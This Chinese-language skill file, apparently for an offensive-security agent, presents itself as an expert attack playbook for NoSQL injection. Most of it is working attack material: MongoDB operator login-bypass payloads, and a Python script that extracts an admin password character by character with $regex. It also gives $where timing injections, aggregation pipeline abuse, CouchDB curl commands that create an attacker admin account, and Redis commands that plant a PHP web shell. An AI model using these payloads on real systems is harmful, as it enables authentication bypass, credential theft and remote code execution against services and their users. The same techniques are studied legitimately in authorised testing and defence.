---
name: nosql-injection
description: >-
  NoSQL 注入——MongoDB 操作符、JSON 查询对象、灵活搜索过滤、后端查询 DSL 致数据或逻辑滥用时用。
category: web
layer: technique
tags: [technique, web, nosql, injection]
---

# 技能：NoSQL 注入 — 专家攻击剧本

> **加载判据**：NoSQL 注入与 SQL 注入有本质区别。
## 1. 核心概念 —— operator 注入

**SQL 注入**突破字符串字面量。  
**NoSQL 注入**注入**查询 operator**，从而改变查询逻辑。

MongoDB 示例 —— 正常查询：
```javascript
db.users.find({username: "alice", password: "secret"})
```

通过 JSON operator 注入：
```json
{
  "username": "admin",
  "password": {"$gt": ""}
}
```
→ 变为：`find({username:"admin", password:{$gt:""}})` → password > "" → 恒为真！
## 2. MongoDB —— 登录绕过

### JSON Body 注入（使用 JSON Content-Type 的 API）
```json
POST /api/login
Content-Type: application/json

{"username": "admin", "password": {"$ne": "invalid"}}
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$ne": "invalid"}, "password": {"$ne": "invalid"}}
{"username": "admin", "password": {"$regex": ".*"}}
```

### PHP `$_POST` 数组注入（URL 编码表单）
```
username=admin&password[$ne]=invalid
username=admin&password[$gt]=
username[$ne]=invalid&password[$ne]=invalid
username=admin&password[$regex]=.*
```

### Ruby / Python `params` 数组注入
与 PHP 相同 —— 用方括号表示法注入对象：
```
?username[%24ne]=invalid&password[%24ne]=invalid
```
`%24` = URL 编码的 `$`
## 3. 用于注入的 MongoDB operator

| Operator | 含义 | 使用场景 |
|---|---|---|
| `$ne` | 不等于 | `{"password": {"$ne": "x"}}` → 恒匹配 |
| `$gt` | 大于 | `{"password": {"$gt": ""}}` → 所有非空口令均匹配 |
| `$gte` | 大于等于 | 与 $gt 类似 |
| `$lt` | 小于 | `{"password": {"$lt": "~"}}` → 所有 ASCII 均匹配 |
| `$regex` | 正则匹配 | `{"username": {"$regex": "adm.*"}}` |
| `$where` | JS 表达式 | 最危险 —— 代码执行 |
| `$exists` | 字段存在 | `{"admin": {"$exists": true}}` |
| `$in` | 在数组中 | `{"username": {"$in": ["admin","user"]}}` |
## 4. 通过 $REGEX 盲提取数据

类似 SQLi 中的二分查找，使用 `$regex` 逐字符提取字段值：

```json
// admin 的口令是否以 'a' 开头？
{"username": "admin", "password": {"$regex": "^a"}}

// admin 的口令是否以 'b' 开头？
{"username": "admin", "password": {"$regex": "^b"}}

// 继续：逐位缩小范围
{"username": "admin", "password": {"$regex": "^ab"}}
{"username": "admin", "password": {"$regex": "^ac"}}
```

**响应差异**：登录成功 vs 登录失败 = 布尔 oracle。

**自动化**：使用 NoSQLMap，或编写自定义脚本对字符集做二分搜索。
## 5. MongoDB $WHERE 注入（JS 执行）

`$where` 在 MongoDB 上下文中求值 JavaScript。  
**只能使用当前文档的字段** —— 无法访问系统。但可用于逻辑滥用：

```json
{"$where": "this.username == 'admin' && this.password.length > 0"}

// 通过时序盲提取：
{"$where": "if(this.username=='admin'){sleep(5000);return true;}else{return false;}"}

// 用 JS 做正则：
{"$where": "this.username.match(/^adm/) && true"}
```

**限制**：`$where` 不提供 OS 命令执行 —— 属于**服务端 JS 注入**（不要与命令注入混淆）。
## 6. 聚合管道注入

当用户可控数据进入 `$match` 或 `$group` 阶段时：

```javascript
// 存在漏洞的代码：
db.collection.aggregate([
  {$match: {category: userInput}},  // userInput = {"$ne": null}
  ...
])
```

注入 operator 以绕过：
```json
// 以对象形式输入：
{"$ne": null}  → 匹配所有 category
{"$regex": ".*"}  → 匹配所有
```## 7. 针对 NoSQL 的 HTTP 参数污染

某些框架（Express.js、PHP）会把重复参数解析为数组：
```
?filter=value1&filter=value2 → filter = ["value1", "value2"]
```

在 Node.js 中利用 `qs` 库的解析行为：
```
?filter[$ne]=invalid
→ 解析为：filter = {$ne: "invalid"}
→ NoSQL operator 注入
```## 8. CouchDB 攻击

### HTTP Admin API（若暴露）
```bash
# 列出数据库：
curl http://target.com:5984/_all_dbs

# 读取某库中的所有文档：
curl http://target.com:5984/DATABASE_NAME/_all_docs?include_docs=true

# 创建 admin 账号（若允许匿名访问）：
curl -X PUT http://target.com:5984/_config/admins/attacker -d '"password"'
```## 9. Redis 注入

Redis 暴露（6379）且无认证 —— 通过输入被用于 Redis 查询而造成的命令注入：

```
# 通过 SSRF 或直接注入：
SET key "<?php system($_GET['cmd']); ?>"
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
BGSAVE
```

**认证绕过**（较老的 Redis 使用简单口令的 `requirepass`）：
```
AUTH password
AUTH 123456
AUTH redis
AUTH admin
```## 10. 检测 payload

把这些发送到任何由 NoSQL 后端处理的输入：

```
true, $where: '1 == 1'
, $where: '1 == 1'
$where: '1 == 1'
', $where: '1 == 1
1, $where: '1 == 1'
{ $ne: 1 }
', sleep(1000)
1' ; sleep(1000)
{"$gt": ""}
{"$ne": "invalid"}
[$ne]=invalid
[$gt]=
```

**JSON 变体**测试（若端点是表单形式，把 Content-Type 改为 `application/json`）：
```json
{"username": "admin", "password": {"$ne": ""}}
```## 11. NoSQL 与 SQL —— 关键差异

| 方面 | SQLi | NoSQLi |
|---|---|---|
| 语言 | SQL 语法 | 查询 operator 对象 |
| 注入载体 | 字符串拼接 | 对象/operator 注入 |
| 常见信号 | 引号破坏响应 | `{$ne:x}` 改变响应 |
| 提取方法 | UNION / 报错注入 | `$regex` 字符 oracle |
| 认证绕过 | `' OR 1=1--` | `{"password":{"$ne":""}}` |
| OS 命令 | xp_cmdshell（MSSQL） | 罕见（需要 `$where` + CVE） |
| 指纹识别 | 数据库特有的错误信息 | "cannot use $" 错误 |
## 12. 测试检查清单

```
□ 用 {"$ne": "invalid"} JSON body 测试登录字段
□ 测试 URL 编码表单：password[$ne]=invalid
□ 用 $regex 测试字段值的盲枚举
□ 尝试带 sleep() 的 $where 做时间盲注
□ 检查 5984 端口的 CouchDB（未认证 admin）
□ 检查 6379 端口的 Redis（未认证）
□ 在表单端点尝试 Content-Type: application/json
□ 留意 operator 相关错误信息（"BSON"、"operator"、"$not allowed"）
```## 13. 盲 NoSQL 提取自动化

### $regex 逐字符提取（Python 模板）

```python
import requests
import string

url = "http://target/login"
charset = string.ascii_lowercase + string.digits + string.punctuation
password = ""

while True:
    found = False
    for c in charset:
        payload = {"username": "admin", "password[$regex]": f"^{password}{c}.*"}
        r = requests.post(url, json=payload)
        if "success" in r.text or r.status_code == 302:
            password += c
            found = True
            print(f"Found: {password}")
            break
    if not found:
        break

print(f"Final password: {password}")
```

### 通过 URL 编码 GET 参数使用 $regex

```
username=admin&password[$regex]=^a.*
username=admin&password[$regex]=^ab.*
# 遍历字符集直到登录成功
```

### 重复键绕过

```json
// 当应用检查一个键却处理另一个键时：
{"id": "10", "id": "100"}
// JSON 解析器通常使用最后一次出现的值
// 绕过：WAF 校验 id=10，应用处理 id=100
```## 14. 聚合管道注入

当用户输入进入 MongoDB 聚合管道阶段时：

```javascript
// 若用户控制 $match 阶段：
db.collection.aggregate([
  { $match: { user: INPUT } }  // 输入来自用户
])

// 注入：提供对象而非字符串
// INPUT = {"$gt": ""} → 匹配所有文档

// $lookup 用于跨集合数据访问：
// 若 $lookup 阶段可注入：
{ $lookup: {
    from: "admin_users",       // 攻击者选择的集合
    localField: "user_id",
    foreignField: "_id",
    as: "leaked"
}}

// $out 把结果写入新集合：
{ $out: "public_collection" }  // 把查询结果写入可访问的集合
```

### $where JavaScript 执行

```javascript
// $where 允许任意 JavaScript（危险）：
db.users.find({ $where: "this.username == 'admin'" })

// 若输入进入 $where：
// 注入：' || 1==1 || '
// 或者：'; return true; var x='
// 时间型：'; sleep(5000); var x='
// 数据外带：'; if(this.password[0]=='a'){sleep(5000)}; var x='
```

**参考**：Soroush Dalili —— "MongoDB NoSQL Injection with Aggregation Pipelines"（2024）

**注意：** `$where` 会在服务端运行 JavaScript。除了逻辑滥用与时序 oracle 之外，历史上未对 V8 沙箱做严格限制的旧版 MongoDB 曾引发 RCE 担忧；建议把任何 `$where` sink 都视为高风险。
